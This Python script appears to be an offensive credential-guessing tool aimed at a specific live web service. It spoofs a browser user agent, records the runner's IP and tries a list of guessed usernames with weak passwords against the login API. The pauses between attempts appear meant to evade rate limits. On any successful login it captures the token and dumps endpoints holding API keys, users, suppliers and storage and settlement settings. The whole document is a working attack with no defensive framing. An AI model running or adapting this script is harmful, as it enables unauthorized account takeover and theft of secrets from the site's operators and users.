import json, time, urllib.request, urllib.error

BASE = "https://k.hotkey.top"
UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0 Safari/537.36"
START = time.time()

def req(method, path, body=None, headers=None, timeout=15):
    data = json.dumps(body).encode() if body is not None else None
    h = {"User-Agent": UA, "Accept": "application/json"}
    if data is not None:
        h["Content-Type"] = "application/json"
        h["Origin"] = BASE
        h["Referer"] = BASE + "/"
    h.update(headers or {})
    r = urllib.request.Request(BASE + path, data=data, method=method, headers=h)
    try:
        with urllib.request.urlopen(r, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return -1, repr(e)

def ip():
    try:
        j = json.loads(urllib.request.urlopen(urllib.request.Request("https://api.ipify.org?format=json", headers={"User-Agent": UA}), timeout=10).read())
        return j.get("ip", "")
    except Exception as e:
        return "?"

print("K0102 ORACLE START ts=%s" % time.strftime("%FT%TZ", time.gmtime()), flush=True)
print("RUNNER_IP", ip(), flush=True)

# calibration
st, b = req("GET", "/api/auth/turnstile-config")
print("TURNSTILE_CONFIG", st, b[:300], flush=True); time.sleep(8)

st, b = req("POST", "/api/auth/login", {"username": "admin", "password": "oracle-probe-1"})
print("LOGIN admin/oracle-probe-1 -> %s %s" % (st, b[:300].replace("\n", " ")), flush=True); time.sleep(8)

st, b = req("POST", "/api/auth/login", {"username": "zz_nonexist_91827", "password": "wrongpw"})
print("LOGIN zz_nonexist_91827/wrongpw -> %s %s" % (st, b[:300].replace("\n", " ")), flush=True); time.sleep(8)

# candidate supplier/staff usernames (fresh, not previously tested), 1 weak password each
pairs = [
    ("lisi", "123456"),
    ("example", "123456"),
    ("zhangsan", "123456"),
    ("supplier1", "123456"),
    ("supplier_admin", "123456"),
    ("hotkey", "hotkey123"),
    ("hotkeyadmin", "123456"),
    ("bggadmin", "123456"),
    ("bgg_admin", "123456"),
    ("bgg2026", "123456"),
    ("salesperson", "123456"),
    ("purchaser", "123456"),
    ("settlement", "123456"),
    ("lead", "123456"),
    ("vendor", "123456"),
]

def dump_with_token(tok):
    eps = ["/api/auth/me", "/api/settings/api-keys", "/api/account/api-keys", "/api/auto-ops/deepseek",
           "/api/settings/oss-storage", "/api/settings/vk-settlement-push", "/api/settings/notifications",
           "/api/users", "/api/suppliers", "/api/uploads", "/api/keys", "/api/auto-ops/overview",
           "/api/stations/model-gaps/supplier", "/api/announcements/latest", "/openapi/v1/key-types"]
    for ep in eps:
        s2, b2 = req("GET", ep, headers={"Authorization": "Bearer " + tok})
        print("@@ %s -> %s" % (ep, s2), b2[:3000].replace("\n", " "), flush=True)
        time.sleep(2)

def run_pairs(pairs):
    for u, p in pairs:
        st, b = req("POST", "/api/auth/login", {"username": u, "password": p})
        msg = b[:400].replace("\n", " ")
        print("LOGIN %s/%s -> %s %s (t=%.0f)" % (u, p, st, msg, time.time() - START), flush=True)
        if st == 200:
            print("WIN_LOGIN", u, p, b[:2000], flush=True)
            try:
                j = json.loads(b)
                tok = j.get("token") or j.get("access_token") or j.get("data", {}).get("token")
            except Exception:
                tok = None
            if tok:
                print("WIN_TOKEN", tok, flush=True)
                dump_with_token(tok)
            return True
        time.sleep(10)
    return False

if not run_pairs(pairs):
    # second password on the two most likely existing-ish names if no non-gated hit
    extra = [("root", "Root@123"), ("admin", "admin123")]
    run_pairs(extra)

print("DONE_ORACLE elapsed=%.0f" % (time.time() - START), flush=True)
